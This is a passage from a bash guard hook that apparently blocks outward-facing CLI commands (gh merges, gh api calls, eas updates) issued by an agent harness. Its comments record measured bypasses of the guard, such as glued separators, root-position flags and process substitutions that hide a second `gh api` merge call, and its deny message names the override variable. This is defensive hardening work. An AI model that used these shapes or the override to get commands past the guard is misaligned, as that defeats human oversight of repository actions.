# `eas update`), on one line that must match and one that must not: one grep, about 25 ms.
if [ "$(printf 'NPM X EAS UPDATE\nnpm x eas status\n' | grep -Eic "${_OUT_NPMX_PREFIX}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(update|publish|submit)${_OUT_POS_SUFFIX}" 2>/dev/null)" != 1 ]; then
  _out_tools_wrong
fi

# _OUT_GH_GLOBALS — the ROOT-POSITION flag slot, between `gh` and its namespace.
#
# TAKEN BY REFERENCE from lib/cmd-detect.sh's _CMD_GH_GLOBALS, NOT re-spelled here. The lib
# is sourced at the fail-closed check far above, so the constant is already in scope, and
# this mirrors what `_OUT_POS_PREFIX` was deliberately changed to do on 2026-09-05 —
# interpolate the lib's text rather than duplicate it. Two literal copies of one grammar is
# precisely how `_CMD_POS_SUFFIX`/`_OUT_POS_SUFFIX` and the `_CMD_POS_PREFIX`
# redirect-absorption gap each became a live bypass: the guard's copy fell behind the lib's
# and nothing compared them. A future guard-local widening can still reassign this after the
# fact, exactly as the other `_OUT_*` constants do — but it must be a deliberate edit, not
# a copy that silently rots.
#
# `_OUT_SEP` above already absorbs a REDIRECT in this slot; what it never modelled is a
# FLAG. `gh -R owner/repo pr merge 42` therefore matched none of this file's `gh` needles,
# and because the merge block is `if -gt 1 / elif -eq 1 / fi` with NO else, a zero
# occurrence count skipped the repo-retarget check, the --auto carve-out and the --admin
# deny together — a total bypass, not a narrowed one. `merge` is also absent from
# GH_MUTATING_RE by design, so nothing downstream re-caught it. Measured live on
# origin/main 2026-09-13, including with the retarget pointed at THIS repository.
# todos/archive/P0-2026-09-13-repo-retarget-flag-in-root-position-defeats-both-merge-guards.md
_OUT_GH_GLOBALS="$_CMD_GH_GLOBALS"

# _OUT_GH_GLOBALS_GRANT — the SAME slot, but separator-safe, for the ONE read in this file
# whose downstream check decides an ALLOW.
#
# WHY A SECOND CONSTANT (CRITICAL, found in review of the change that added the first one).
# The wide form's generic arm is `-[^[:space:]]+`, which does NOT exclude `;`, `&` or `|`.
# On every DENY-shaped needle that is the safe direction — an over-wide capture can only
# ever ADD a deny. The clause cut feeding the `--auto` carve-out is the single exception,
# and this file's own comment above that cut already says so: it is "the ONE
# _OUT_POS_SUFFIX-family clause-cut whose downstream check decides an ALLOW on flag
# presence". There, a dash-token GLUED to a separator lets the globals run swallow the
# separator, so the clause STARTS INSIDE A PREVIOUS COMMAND and that command's standalone
# `--auto` grants the carve-out to a merge that never carried one:
#
#     gh --auto -x;gh pr merge 42   ->  CLAUSE [gh --auto -x;gh pr merge 42]
#                                       fields <gh> <--auto> <-x;gh> <pr> <merge> <42>
#
# Measured against main's guard, with controls, on all four separators: the glued rows were
# ALLOW here and DENY on main, while the SPACED sibling (`gh --auto -x ; gh pr merge 42`)
# denied on both — so the glue is the vector, not the token. `_OUT_POS_SUFFIX_MERGE_CLAUSE`
# had closed this same false-ALLOW on the TRAILING side; the wide globals form re-opened it
# on the LEADING side. Narrowing is the safe direction HERE and only here: no clause means
# `HAS_REAL_AUTO=no`, which denies.
#
# NARROWING THE FLAG ARMS IS NOT THE WHOLE STORY, and the sentence above must not be read as
# a completeness claim. The clause can also begin in a previous command through the REDIRECT
# arm, which interpolates the shared `_CMD_REDIR` whose target class admits `(` — a process
# substitution reads as "a redirect to a file named `(gh`". That family is closed at the
# clause's sigil mask further down (widened to `[$(`]`), not here, because narrowing
# `_CMD_REDIR` itself would change every consumer of the lib.
#
# POLARITY, because it inverts between consumers: `lib/cmd-detect.sh` records EARLIER
# ANCHORING as an accepted residual and argues it fails CLOSED. That is true of its own
# deny-shaped consumer. At THIS cut the same earlier anchor is a false ALLOW. A residual's
# direction is a property of the consumer, not of the pattern.
_OUT_GH_GLOBALS_GRANT='(([[:space:]]+(-R[[:space:]]+[^[:space:];&|]+|--repo[[:space:]]+[^[:space:];&|]+|-[^[:space:];&|]+))|([[:space:]]*'"$_CMD_REDIR"'))*'

# _OUT_GH_GLOBALS_SEPSAFE — the wide grammar with `;&|` excluded from EVERY class, value
# token included. Used at exactly one site: counting `gh api` occurrences.
#
# WHY A COUNT NEEDS ITS OWN GRAMMAR (CRITICAL, found in round-2 security review of the change
# that added the value arm). Adding `(...)?` to an arm strictly GROWS the language each needle
# matches, and on every boolean read that is monotone — a string that matched before still
# matches. An OCCURRENCE COUNT is not a boolean read and is not monotone: a longer match
# absorbs text that would otherwise have started a SECOND match, so growing the language can
# LOWER the count. The wide value token excludes only whitespace, so it swallows a separator
# and the command after it:
#
#     gh -a api -c x;gh api /a/b
#       main  ->  [gh -a api ] [;gh api ]        COUNT=2  -> ambiguity DENY
#       wide  ->  [gh -a api -c x;gh api ]       COUNT=1  -> no deny      (` -c` ate ` x;gh`)
#
# `gh api` is the ONLY single-token gh needle in this file; every other family is two-token
# (`pr merge`, `pr create|comment`, `release …`, `repo …`) and cannot collapse THROUGH THE
# VALUE ARM — but NOT for the reason an earlier draft gave, and the correction matters because the
# wrong test would mislead anyone adding a needle. That draft said "the second token is not a
# dash token and so can never be a flag's value", which is BACKWARDS: a non-dash token is
# exactly what QUALIFIES as a value (` -a pr` matches this grammar).
#
# The real immunity is that each globals arm carries at most ONE optional value slot. A
# two-token needle's FIRST token can be eaten as a value, but its SECOND can then neither open
# a fresh arm (it is not a dash token) nor be consumed (the slot is spent), so no single match
# absorbs a whole second occurrence. Measured against the live constant:
#
#     ' -a pr'           MATCHES    (the first token IS consumable)
#     ' -a pr merge'      REFUSES    <- the immunity
#     ' -a pr -b merge'   MATCHES    <- a dash token restores a slot, so the shape is not the limit
#
# Note the immunity is about absorbing a WHOLE second occurrence, not about spans never
# crossing a separator: `gh -a x;gh pr merge 42` does match as ONE span. It counts 1 because
# there is only one `pr merge` in it, and a genuine second occurrence still counts 2.
#
# THAT SCOPE IS LOAD-BEARING AND WAS MISSING FROM THE FIRST DRAFT, which said only "cannot
# collapse". The value arm is not the only collapse mechanism: `_OUT_SEP` interpolates the
# shared `_CMD_REDIR`, whose target class admits `(`, so a process substitution collapses the
# TWO-token families too. Measured on both revisions —
# `gh -a -c <(gh pr merge 7) pr merge 42` counts ONE merge occurrence on main AND on this
# branch, where the `;` spelling counts two. PRE-EXISTING and identical to main, so this
# change neither opened nor closed it, and no live ALLOW was found: five variants, including
# a real `--auto` on the outer merge with a decoy glued to the hidden inner one, all still
# DENY, and what refuses is the clause SIGIL MASK, by construction: the collapse IS the span
# absorbing ` <(gh`, so the `(` is necessarily inside the clause. TWO EARLIER DRAFTS OF THIS
# PARAGRAPH WERE WRONG AND THE SECOND WAS WRONG WHILE CORRECTING THE FIRST, so the measurement
# is written out rather than summarised. Draft 1 said the cut "happens not to find a real
# `--auto`" (accidental). Draft 2 said the clause "DOES contain a real `--auto`". Measured:
#
#   cmd     gh -a -c <(gh pr merge 7 --auto) pr merge 42 --auto --squash
#   CLAUSE  [gh -a -c <(gh pr merge 7 --auto]
#
# The clause STOPS AT THE CLOSING PAREN — `_OUT_POS_SUFFIX_MERGE_CLAUSE`'s continuation class
# excludes `)` — so it never reaches the outer merge's arguments at all. The `--auto` inside it
# is the INNER DECOY on the non-executing `pr merge 7`, and the clause is BYTE-IDENTICAL whether
# or not the outer, really-executing merge carries one. So draft 2 had the right conclusion
# about the mask and the wrong subject for `--auto`.
#
# THAT MAKES THE MASK LOAD-BEARING IN GENERAL, NOT FOR ONE ROW. Draft 2 also said removing `(`
# from the mask "flips exactly this row and leaves the others untouched". False: it equally
# flips `gh -a -c <(gh pr merge 7 --auto) pr merge 42`, where the real merge carries NO
# authorisation at all and the decoy alone would grant the carve-out. Both are pinned below.
# The exposure today is the MISCOUNT, not a grant — but whoever fixes the count must fix the
# CLAUSE CAPTURE BOUNDARY too, or relaxing the mask reintroduces this class. Tripwire rows in
# test-guard-outward-cli.sh so a flip to ALLOW cannot be silent.
# Do not read "cannot collapse" as "is counted correctly". Measured on all four
# separators, glued and spaced, with `gh api /repos/o/r` ALLOW and `gh api -X POST …` DENY as
# in-band controls.
#
# PROVED UNFIXABLE VIA OCCURRENCE COUNTING, not merely left open — see
# todos/P2-2026-09-14-two-token-gh-needles-miscount-occurrences-through-a-process-substitution.md
# (status: blocked; not archived — one decision remains: whether to accept the
# tripwire-pinned residual as the permanent posture for the two-token families).
# The more severe residual that investigation surfaced is NOT that decision and is
# NOT on this ordering axis — it is already filed separately as
# todos/archive/P1-2026-09-16-gh-api-field-mutation-passes-both-merge-guards.md.
# Two repair attempts were measured and rejected: a gh-api-style separator-safe grammar
# (max()'d against the wide count, mirroring `_OUT_GH_GLOBALS_SEPSAFE`/`_OUT_SEP_SEPSAFE`
# below) returns count=1 under BOTH grammars for this exact shape, because the nested
# invocation's own "gh" is the ONLY "gh" reachable to complete ITS OWN match — the outer,
# really-executing verb has no separate "gh" to anchor a second, non-overlapping match under
# any separator narrowing. A "does the matched span cross a command-position boundary" check
# was tried next and rejected too: it reddened 23 unrelated, already-correct assertions
# (ordinary interior redirects like `gh pr 2>&1 merge`, and glued `;`/`&&`/`||` before an
# UNRELATED preceding `gh` command) because those legitimately contain anchor-class bytes as
# redirect/glue syntax, not as evidence of a hidden second command. See
# docs/solutions/logic-errors/widening-is-monotone-on-a-boolean-read-not-on-a-count-2026-09-14.md
# for the full mechanism and both rejected approaches.
#
# The `-X`/`--method` check is NOT a sufficient compensating control. It does still fire on the
# collapsed clause, but the ambiguity refusal also covered mutations carrying no `-X` at all:
# `gh -a api -c x;gh api -f a=b /repos/o/r/merges` (real gh sends POST when fields are present)
# and the `--input -` form were main-DENY / branch-ALLOW.
#
# ANCHORS, NOT SEPARATORS — and getting this wrong is how the first version of this constant
# shipped with the bypass still live (round-3 review, 2026-09-14). What matters is not "can a
# token contain a separator" but "can a token contain a character at which a SECOND COMMAND
# MAY BEGIN". That set is _OUT_POS_PREFIX's own anchor class, `[;&|(` + backtick + `{!]`, and
# it is strictly larger than `;&|`. The first version excluded only the three separators, so
# a PROCESS SUBSTITUTION — a genuinely executing second command opening at `(` — still
# collapsed both counts and max() restored nothing:
#
#     gh -a api -c <(gh api -f merge_method=squash /repos/o/r/pulls/42/merge)
#       main    ->  COUNT=2  -> ambiguity DENY
#       fix v1  ->  COUNT=1  -> silently ALLOWED, both counts collapsed together
#
# Measured against main's guard paired with main's own lib, with `gh api repos/o/r` allowing
# and the `;` spelling denying on both as in-band controls. `{` and `!` flipped the same way.
# The inner command really runs — `head -c 0 <(touch marker)` creates the marker under bash
# and zsh alike — so this is two real invocations, the inner one a field-bearing POST at a
# pulls/merge endpoint, and the `-X`/`--method` check cannot see it because `-f` carries no
# method token.
#
# The redirect arm is narrowed LOCALLY rather than by touching `_CMD_REDIR`, whose target
# class deliberately admits `(` (the GRANT header above already records that a process
# substitution reads there as "a redirect to a file named `(gh`"). Narrowing the shared lib
# constant would change every consumer of the library; narrowing a copy used at ONE counting
# site changes nothing else. The direction is safe here for the same reason the whole
# constant is: the count is a MAX, so a narrower grammar can only ever RAISE it and add denies.
#
# The count is therefore the MAX of the two grammars, never one or the other: the wide form is
# what the downstream clause cut actually reads, so it must keep its say, while this form
# restores the second occurrence.
#
# WHY MAX AND NOT A SWAP — corrected 2026-09-14, because the first answer given here was
# FALSE and a reader could have "simplified" the code on the strength of it. It claimed this
# grammar "cannot see `gh -t x api …` at all". It sees it perfectly well: SEPSAFE carries the
# same optional-value arm as the wide form, so it parses `-t x` as flag-plus-value and reaches
# `api` exactly as the wide form does. Instrumented at the two count sites,
# `gh -t x api repos/o/r -X POST` and `gh -Z v api repos/o/r --method PUT` both report
# wide=1 sepsafe=1, not sepsafe=0 — and the fail-closed operand `_OUT_SEPSAFE_TAKES_VALUE`
# exists precisely to REQUIRE that, so the false prose
# contradicted a true assertion in its own file.
#
# The real reason is that MAX IS SAFE REGARDLESS OF WHICH SIDE IS HIGHER, and that is the whole
# claim — no directional invariant is needed or asserted. An earlier draft said "the two
# grammars disagree only where the WIDE form spans a command boundary the narrow one refuses,
# and there the narrow count is the HIGHER one". Measured false: the narrow grammar's stricter
# classes can make the WHOLE anchored match fail where the wide one parses, so sepsafe can be
# strictly LOWER, including zero — `gh -c a;b api /repos/o/r` gives wide=1 sepsafe=0, as do
# `gh -x a(b api …` and `gh -x ; api …`.
#
# THAT FALSE INVARIANT WAS THE DANGEROUS PART, not the wording: a maintainer who believed
# "narrow is always higher" could drop the WIDE side of the max as redundant, which would
# silently undercount any real `gh api` whose flag value carries a boundary character. Max
# needs no claim about what either form can or cannot see; that is the property that makes it
# safe to state, and it is the only property the code relies on.
# The token classes below exclude whitespace plus EVERY character in _OUT_POS_PREFIX's
# command-position anchor set, and the redirect arm is a LOCAL variant of _CMD_REDIR (narrower
# on the anchor bytes, WIDER on `)`; the two classes are incomparable, not nested) for the
# same reason — see the header's "ANCHORS, NOT SEPARATORS" paragraph.
_OUT_SEPSAFE_TOK='[^[:space:];&|(`{!]'
_OUT_SEPSAFE_REDIR='([0-9]*|[{]([A-Za-z_][A-Za-z0-9_]*|[0-9]+)[}][[:space:]]*)?&?[<>]+&?[|!]?[[:space:]]*'"$_OUT_SEPSAFE_TOK"'+'
# _OUT_SEP interpolates the SHARED _CMD_REDIR, whose target class admits `(` — so the
# globals-to-namespace separator absorbs ` <(gh` even when the globals arms cannot. Measured:
# narrowing only this constant's own arms flipped the bare `(`/`{`/`!` openers but left the
# process substitution matching as ONE span, because the crossing happened in _OUT_SEP. The
# count-only needle therefore needs a separator-safe SEP as well as separator-safe globals.
_OUT_SEP_SEPSAFE='([[:space:]]*'"$_OUT_SEPSAFE_REDIR"')*[[:space:]]+'
_OUT_GH_GLOBALS_SEPSAFE='(([[:space:]]+(-R[[:space:]]+'"$_OUT_SEPSAFE_TOK"'+|--repo[[:space:]]+'"$_OUT_SEPSAFE_TOK"'+|-'"$_OUT_SEPSAFE_TOK"'+([[:space:]]+'"$_OUT_SEPSAFE_TOK"''"$_OUT_SEPSAFE_TOK"'*)?))|([[:space:]]*'"$_OUT_SEPSAFE_REDIR"'))*'

# Fail closed if either form lost its shape. NOT an emptiness test: both are single-quoted
# literals concatenated with "$_CMD_REDIR", so each is ~100 bytes even when _CMD_REDIR is
# empty — a `-z` test on them is structurally unreachable and asserts nothing (review, and
# measured by re-running the assignment with _CMD_REDIR=''). What an empty _CMD_REDIR
# actually costs is the REDIRECT arm alone, not "every needle": the flag arms still match.
# So assert the shape each form must have, and assert that the grant form is the NARROW one.
# ASSERT THE PROPERTY, NOT A SPELLING (rewritten 2026-09-13 after both reviewers found the
# first version weaker than its own comment). Requiring the narrow class to appear SOMEWHERE
# in the grant form was satisfied by its `-R` and `--repo` arms alone — so the GENERIC arm,
# the one that carried the round-1 defect, could be reverted to the wide class with the
# assertion silent. Worse, those two named arms are effectively unreachable at the grant cut:
# gh_pr_clause_has_repo denies any `-R`/`--repo` command earlier in the same block, so the
# assertion was keying on arms that can never be exercised there.
#
# The operands below are spelling-INDEPENDENT in the narrowing direction, which matters
# because the first version also broke against its own fix: pinning an exact literal class
# meant tightening that class (as the process-substitution repair does) tripped the
# assertion and denied every gated command until the assertion itself was edited.
#   1. the wide form still carries its --repo arm;
#   2. the grant form is NOT the wide form (catches a wholesale swap);
#   3. RETIRED 2026-09-13, and retired rather than repaired because the repair is the same
#      class of mistake. It was `grep -qF -- '|-[^[:space:]]+)'` on the grant form: a fixed
#      string naming the wide form's generic arm AS IT WAS SPELLED THAT DAY. Adding the
#      separate-arg value arm to that arm changed its spelling to
#      `-[^[:space:]]+([[:space:]]+[^-[:space:]][^[:space:]]*)?`, so the pinned literal now
#      occurs in NEITHER form and the operand could not fire against any input — INERT while
#      green, which is the defect this file already records twice (the `grep -c` line count
#      and the `grep -o | wc -l` class count). Re-pinning the new spelling would only reset
#      the clock. Operand 3b already asks the same question behaviourally, per arm, per
#      separator, and it CAUGHT the mutant operand 3 was meant to catch (measured: a grant
#      form whose generic arm is widened to the new wide spelling spans ` -x;y`);
#   3b. the separator-safe class occurs at least ONCE PER `-`-ARM (three of them). Operand 3
#      is a fixed-string test, so review measured it silent under two degradations its
#      wording implied it covered: REORDERING the alternation so the generic arm comes first
#      and is widened, and widening only PART of the class (`-[^[:space:];]+`). A count is
#      spelling-independent and catches removing the class from any single arm in any order.
#      The behavioural glue rows catch both mutants as well, so this operand is redundant
#      coverage — which is why it could be made behavioural without losing anything. NO ROW
#      COUNT IS GIVEN HERE ON PURPOSE. Three different pairs of numbers have been written
#      into this comment; the first was retyped from an earlier draft, the second from a
#      review, and an attempt to measure the third produced a contaminated figure because the
#      probe's neutralisation of this very assertion silently failed, so every glue row
#      reddened on the wrong reason and the run looked plausible. A count here would be the
#      fourth guess. If you need one, isolate the rows FIRST and prove the isolation with an
#      unmutated control that reddens zero;
#   4. $_CMD_REDIR is non-empty — which costs the REDIRECT arm, not "every needle";
#   5. the two forms DISAGREE about a separate-arg flag they do not name — the wide form
#      spans ` -t x`, the grant form does not. This is the 2026-09-13 value arm, and it is
#      asserted because its absence is a silent, green BYPASS, not an inaccuracy: cobra takes
#      any flag of the TARGET subcommand in root position, so an unnamed separate-arg flag
#      leaves its VALUE where the namespace belongs and the needle never reaches `pr`.
#      `gh -t x pr merge 42 -R other/org` — a cross-repository retarget — was ALLOWED by BOTH
#      layers until that arm landed. The same probe pinned from the other side keeps the
#      grant form narrow, because widening THAT one is a false grant rather than a deny (see
#      this constant's header). One operand, both directions, so "harmonise the two
#      constants" cannot pass.
# Operand 3b asks the grammar a BEHAVIOURAL question instead of counting a literal: fed a
# span that crosses a separator, does the grant form match it WHOLE? The wide form does; a
# correct grant form cannot. NINE probes: one per `-`-arm per separator, so the coverage is
# per-arm by construction rather than by a total count. Review measured the earlier
# seven-probe version leaving two holes — a form whose `-R` arm re-admitted only `|` matched
# none of the seven — so the count and the claim now agree.
#
# THE COUNTING VERSION SHIPPED TWICE AND WAS WRONG BOTH TIMES, which is why this is
# behavioural. First as `grep -c`, which counts matching LINES — the constant is one line, so
# it returned 1 for every healthy value, fired on every command, and blocked the shell needed
# to fix it. Then as `grep -o | wc -l` on the exact 11-byte class, which fires on a healthy
# but STRICTLY NARROWER definition: adding `(` and a backtick to the class — the documented
# next fix for this very file — scores 0, as does writing the same class as
# `[^;&|[:space:]]`. Measured, with the wide form and the shipped form as controls. A total
# count is also gameable: padding one arm with extra classes reaches the threshold while the
# other arms stay wide.
_OUT_GRANT_SPANS=no
_OUT_SEPSAFE_SPANS=no
for _out_gp in ' -x;y' ' -x&y' ' -x|y' ' -R a;y' ' -R a&y' ' -R a|y' ' --repo a;y' ' --repo a&y' ' --repo a|y'; do
  if grep -qE "^${_OUT_GH_GLOBALS_GRANT}\$" <<< "$_out_gp"; then _OUT_GRANT_SPANS=yes; fi
  # The SEPSAFE form must refuse the same spans, INCLUDING with a value token in play — that
  # is the whole reason it exists, and ' -x y;z' is the probe the grant rows cannot make.
  if grep -qE "^${_OUT_GH_GLOBALS_SEPSAFE}\$" <<< "$_out_gp"; then _OUT_SEPSAFE_SPANS=yes; fi
done
# ONE PROBE PER ANCHOR CHARACTER, with and without a value token in play. Keying these on
# `;&|` alone is exactly how the first version of this constant passed its own assertion while
# a process substitution walked through it.
for _out_gp in ' -x y;z' ' -x y&z' ' -x y|z' ' -R a b;z' ' --repo a b|z' \
               ' -x y(z' ' -x y`z' ' -x y{z' ' -x y!z' \
               ' -a b -c <(z' ' -a b -c >(z' ' -a b -c<(z' \
               ' -x (z' ' -x `z' ' -x {z' ' -x !z'; do
  if grep -qE "^${_OUT_GH_GLOBALS_SEPSAFE}\$" <<< "$_out_gp"; then _OUT_SEPSAFE_SPANS=yes; fi
done
# Operand 5: a SEPARATE-ARG flag neither form names. The wide form must span it whole; the
# grant form must not. Probed rather than pattern-matched, so the assertion survives a
# re-spelling of either arm — which is exactly how operand 3 went inert.
#
# PROBE $_OUT_GH_GLOBALS, NOT $_CMD_GH_GLOBALS, and the difference is not cosmetic even though
# the two are equal today. Every gh needle in THIS file is built from `$_OUT_GH_GLOBALS`; the
# lib constant reaches them only through the one-line `_OUT_GH_GLOBALS="$_CMD_GH_GLOBALS"`
# above — an assignment whose own header invites a future editor to reassign it
# ("A future guard-local widening can still reassign this after the fact"). The first version
# of this operand probed the LIB constant, so reassigning _OUT_GH_GLOBALS to the pre-value-arm
# spelling left the assertion SILENT (operand 1 still sees `--repo`, operand 2 still sees two
# different strings) while every needle in this file reverted and the P0's headline bypass
# reopened. Measured in security review: on that mutant `gh -t x pr merge 42` and
# `gh -t x pr merge 42 -R other/org` both went ALLOW where the unmutated copy denies, with
# `gh pr merge 42` still denying to prove the hook had not merely crashed. ASSERT THE
# CONSTANT THE CONSUMERS READ, not the one it happens to be copied from.
_OUT_WIDE_TAKES_VALUE=yes
_OUT_GRANT_TAKES_VALUE=no
_OUT_SEPSAFE_TAKES_VALUE=yes
for _out_vp in ' -t x' ' -Z somevalue' ' --match-head-commit abc123'; do
  if ! grep -qE "^${_OUT_GH_GLOBALS}\$" <<< "$_out_vp"; then _OUT_WIDE_TAKES_VALUE=no; fi
  if grep -qE "^${_OUT_GH_GLOBALS_GRANT}\$" <<< "$_out_vp"; then _OUT_GRANT_TAKES_VALUE=yes; fi
  # SEPSAFE must take a value like the wide form; without it the gh api count would MISS
  # `gh -t x api …` entirely and the max would silently fall back to the wide count alone.
  if ! grep -qE "^${_OUT_GH_GLOBALS_SEPSAFE}\$" <<< "$_out_vp"; then _OUT_SEPSAFE_TAKES_VALUE=no; fi
done
if ! grep -qF -- '--repo' <<< "$_OUT_GH_GLOBALS" \
   || [ "$_OUT_GH_GLOBALS_GRANT" = "$_OUT_GH_GLOBALS" ] \
   || [ "$_OUT_WIDE_TAKES_VALUE" != yes ] \
   || [ "$_OUT_GRANT_TAKES_VALUE" != no ] \
   || [ "$_OUT_GRANT_SPANS" = yes ] \
   || [ "$_OUT_SEPSAFE_TAKES_VALUE" != yes ] \
   || [ "$_OUT_SEPSAFE_SPANS" = yes ] \
   || [ -z "${_CMD_REDIR:-}" ]; then
  deny "guard-outward-cli: the root-position flag grammar lost its shape — _OUT_GH_GLOBALS is missing its --repo arm, _OUT_GH_GLOBALS_GRANT is identical to the wide form or has been widened to span a separator, the wide form has lost the separate-arg value arm that closes unnamed root flags (or the grant form has gained it), _OUT_GH_GLOBALS_SEPSAFE has lost its value arm or gained the ability to span a separator (which silently un-does the gh api occurrence refusal), or \$_CMD_REDIR came back empty (which costs the redirect arm). Any of these silently weakens the gh needles while leaving the suite green, so this fails closed instead. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# ---------- INERT-TEXT PRE-PASS (owner ruling 2026-10-23) ----------
# Of 22 real blocks between 2026-10-12 and 2026-10-23, 10 were false alarms
# (todos/archive/P2-2026-10-23-outward-cli-guard-false-alarms-help-and-prose.md). Two of their
# shapes are not invocations, and this pass REMOVES them from $CMD before any rendering. It only
# ever deletes text, so every check below sees a subset of what it saw before.
#
#   1. The body of a QUOTED heredoc (`<<'EOF'` / `<<"EOF"`, `<<-` too) fed to python/python3/
#      python3.N/node, on a start line holding nothing else but an optional leading
#      `cd <folder> &&|;`. Python never runs a shell line written in its source; the shell
#      strings it could run were already blanked by cmd_bare as quoted spans, so while
#      `python3`/`node` IS python/node this costs no coverage. An UNQUOTED delimiter stays: the
#      shell expands `$(...)` in that body first.
#      Every other heredoc stays visible (the 2026-09-22 ruling: `bash <<EOF`, and a `cat >` file
#      run later, ARE invocations).
#   2. A help-only clause: `railway|eas|gh` + up to 3 lowercase subcommand words + `--help`/`-h`,
#      at a command position (line start, or after an unescaped `; & | (`), with the help flag
#      as the clause's LAST word. A word after `run`/`exec`/`x`/`dlx`/`shell`/`ssh`/`connect`
#      is a program to run (`railway run psql --help` runs psql with the live env), so it is not
#      the shape. Replaced by `true`.
#
# Pass 1 DECLINES (changes nothing) on anything its line-by-line quote model does not cover: any
# other `<<` in the command, any `$(` / `${` / backtick (quotes nest inside them), a start line
# inside a quote or continued from the line above, or a missing terminator. Without these, a
# quote the model misreads could hide a real command in the "body". `#` comments are skipped as
# the shell skips them. It also declines on anything in the command text that can make
# `python3`/`node` run something else: `()`, python/node followed by `(` (a spaced function
# definition), `alias`, `function`, `hash`, `enable`, `PATH=` (the spaced definition and
# `hash -p` were missed until the #1545 review). NOT visible from the text at all, so not
# covered: a python3 that is something else before this command runs (an earlier session's
# PATH, a wrapper on disk) -- the same class as a script written earlier and run now.
# A quote inside another heredoc's body used to desync cmd_bare (docs/harness-residuals.md,
# 2026-10-23); the HEREDOC QUOTE CLOSE pass below now ends that span at the terminator.
# On any awk failure $CMD is kept as is; the checks below then run on the original text.
_out_inert_prepass() {
  awk '
    # Is absolute column p of line s a command position? Line start (unless the line above ends
    # in a backslash), or after an unescaped `; & | (` that is not part of a `>&` `<&` `>|`
    # redirection (whose next word is a FILE name, not a command).
    function cmdpos(s, p,   k, c, b) {
      k = p - 1
      while (k > 0 && (substr(s, k, 1) == " " || substr(s, k, 1) == "\t")) k--
      if (k == 0) return !PREVCONT
      c = substr(s, k, 1); b = (k > 1) ? substr(s, k - 1, 1) : ""
      if (index(";&|(", c) == 0 || b == BS) return 0
      return !((c == "&" || c == "|") && (b == ">" || b == "<"))
    }
    function helpfix(s,   base, last, p, q, e, w, nw, runlike, c, out) {
      out = ""; last = 1; base = 0
      while (match(substr(s, base + 1), /(railway|eas|gh)[[:blank:]]/)) {
        p = base + RSTART; base = p
        if (!cmdpos(s, p)) continue
        q = p + RLENGTH - 1; nw = 0; runlike = 0; e = 0
        while (1) {
          while (substr(s, q, 1) == " " || substr(s, q, 1) == "\t") q++
          w = ""
          while (q <= length(s) && index(" \t;&|()<>", substr(s, q, 1)) == 0) { w = w substr(s, q, 1); q++ }
          if (w == "--help" || w == "-h") { e = q; break }
          if (w !~ /^[a-z][a-z0-9:-]*$/ || runlike || ++nw > 3) break
          if (w ~ /^(run|exec|x|dlx|shell|ssh|connect)$/) runlike = 1
        }
        if (!e) continue
        q = e
        while (substr(s, q, 1) == " " || substr(s, q, 1) == "\t") q++
        c = substr(s, q, 1)
        if (q > length(s) || index(";&|)<>#", c) > 0 || substr(s, q) ~ /^[0-9]+[<>]/) {
          out = out substr(s, last, p - last) "true"; last = e; base = e - 1
        }
      }
      return out substr(s, last)
    }
    BEGIN {
      SQ = sprintf("%c", 39); DQ = "\""; BS = "\\"
      F = "(" SQ "[^" SQ "]*" SQ "|" DQ "[^" DQ "$`" BS BS "]*" DQ "|[^[:space:];&|<>()$`" SQ DQ BS BS "]+)"
      HD = "^[[:blank:]]*(cd[[:blank:]]+" F "[[:blank:]]*(&&|;)[[:blank:]]*)?(python|python3|python3\\.[0-9]+|node)([[:blank:]]+-)?[[:blank:]]+<<-?[[:blank:]]*(" SQ "[A-Za-z_][A-Za-z0-9_]*" SQ "|" DQ "[A-Za-z_][A-Za-z0-9_]*" DQ ")[[:blank:]]*$"
    }
    { L[++n] = $0 }
    END {
      qs = 0; cont = 0; ok = 1
      for (i = 1; i <= n && ok; i++) {
        s = L[i]
        if (qs == 0 && !cont && s ~ HD) {
          d = s; sub(/[[:blank:]]+$/, "", d)
          qc = substr(d, length(d), 1); d = substr(d, 1, length(d) - 1)
          k = length(d); while (k > 0 && substr(d, k, 1) != qc) k--
          dl = substr(d, k + 1); dash = (s ~ /<<-/)
          for (j = i + 1; j <= n; j++) { t = L[j]; if (dash) sub(/^\t+/, "", t); if (t == dl) break }
          if (j > n) { ok = 0; break }
          for (k = i + 1; k < j; k++) B[k] = 1
          i = j; continue
        }
        t = s; gsub(/<<</, "", t)
        if (index(t, "<<") || index(s, "$(") || index(s, "${") || index(s, "`") || index(s, "()") \
            || s ~ /(^|[^A-Za-z0-9_])(alias|function|hash|enable)([^A-Za-z0-9_]|$)/ || s ~ /(^|[^A-Za-z0-9_])PATH=/ \
            || s ~ /(python[0-9.]*|node)[[:blank:]]*\(/) { ok = 0; break }
        cont = 0
        for (k = 1; k <= length(s); k++) {
          c = substr(s, k, 1)
          if (qs == 0) {
            if (c == BS) { if (k == length(s)) cont = 1; k++; continue }
            if (c == "#" && (k == 1 || index(" \t;&|()<>", substr(s, k - 1, 1)) > 0)) break
            if (c == "$" && (substr(s, k + 1, 1) == SQ || substr(s, k + 1, 1) == DQ)) { qs = (substr(s, k + 1, 1) == SQ) ? 3 : 2; k++; continue }
            if (c == SQ) qs = 1; else if (c == DQ) qs = 2
          } else if (qs == 1) { if (c == SQ) qs = 0 }
          else { if (c == BS) { k++; continue }; if ((qs == 2 && c == DQ) || (qs == 3 && c == SQ)) qs = 0 }
        }
      }
      for (i = 1; i <= n; i++) {
        s = (ok && (i in B)) ? "" : L[i]
        PREVCONT = (i > 1 && L[i - 1] ~ /\\$/)
        printf "%s%s", helpfix(s), (i < n ? "\n" : "")
      }
    }'
}
# The command as written, for the string-wrapper scan below: the two passes here rewrite CMD
# (inert lines blanked, a quote closed after a heredoc), and the scan reads heredocs itself.
_OUT_SW_CMD=$CMD
# Never an empty result for a command that holds text: the pass blanks heredoc BODY lines only,
# never the line that opens one, so empty output is a failed awk, kept out like a failed exit
# (it made the empty-rendering check below see an empty command and allow; ND5n).
# Nor one with a different number of lines: the pass blanks lines, it never adds or joins them
# (an awk that printed junk for this program alone was believed; security review, 2026-12-06).
# And not run at all on a command with no `<<` and no `-h` (which `--help` contains): it changes
# only heredoc bodies and help-only clauses, so its output there is the command minus trailing
# newlines (awk joins the lines; `$(...)` drops the rest), dropped here for both. Its output,
# which a replaced awk can forge, is then trusted only where it can change something. Both the
# drop and the count are a fork, not a bash expansion: on 19000 trailing newlines after 100 KB
